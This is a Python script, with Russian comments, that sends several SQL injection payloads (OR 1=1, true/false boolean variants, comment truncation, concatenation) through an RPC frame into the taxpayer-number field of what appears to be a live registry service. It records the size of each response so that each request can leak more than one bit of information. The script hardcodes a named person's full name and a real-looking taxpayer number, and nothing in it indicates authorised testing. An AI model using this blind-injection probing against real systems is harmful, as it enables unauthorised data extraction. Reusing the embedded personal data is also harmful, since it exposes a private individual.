"""Карта тел ответов: что означает каждый размер (57 / 107 / 153 / 200 / 235 B).

Каналы ответа различаются и по байтам, и по тексту. Разные размеры — это
разные состояния приложения (пусто / исключение / ошибка / карточка), а значит
потенциально не один бит на запрос, а несколько. Снимаем тела целиком.

    python3 tools/grp/body_map.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, session_request  # noqa: E402

REAL_UNP = '100870774'
REAL_FIO = 'Готовко Ева Алексеевна'

CASES = [
    ('карточка (точный УНП)', REAL_FIO, REAL_UNP),
    ('нет данных (неверный УНП)', REAL_FIO, 'x100870774'),
    ('инъекция 1=1', REAL_FIO, "x'OR(1=1)--"),
    ('инъекция с ложью', REAL_FIO, "x'OR(1=1)AND'1'='2'--"),
    ('комментарий после точного УНП', REAL_FIO, REAL_UNP + "'--"),
    ('конкатенация', REAL_FIO, REAL_UNP + "||''"),
    ('повтор УНП', REAL_FIO, REAL_UNP + "'AND UNP='" + REAL_UNP),
    ('мусорный хвост', REAL_FIO, REAL_UNP + 'x'),
    ('пустое поле УНП', REAL_FIO, ''),
    ('пустое поле ФИО', '', REAL_UNP),
]


def main():
    out = []
    for label, fio, unp in CASES:
        try:
            frame = build_frame(fio, unp)
            st, data, elapsed = session_request(frame, timeout=60)
            body = data.decode('utf-8', 'replace')
        except Exception as exc:  # noqa: BLE001
            body = 'ОШИБКА %s' % exc
            st, data, elapsed = 0, b'', 0
        print('--- %s: %d B, статус %s' % (label, len(data), st))
        print(body[:400])
        print()
        out.append({'case': label, 'fio': fio, 'unp': unp, 'status': st,
                    'bytes': len(data), 'body': body[:2000]})
    path = '/vercel/share/v0-project/data/grp/body_map.json'
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('сохранено: %s' % path)


if __name__ == '__main__':
    main()
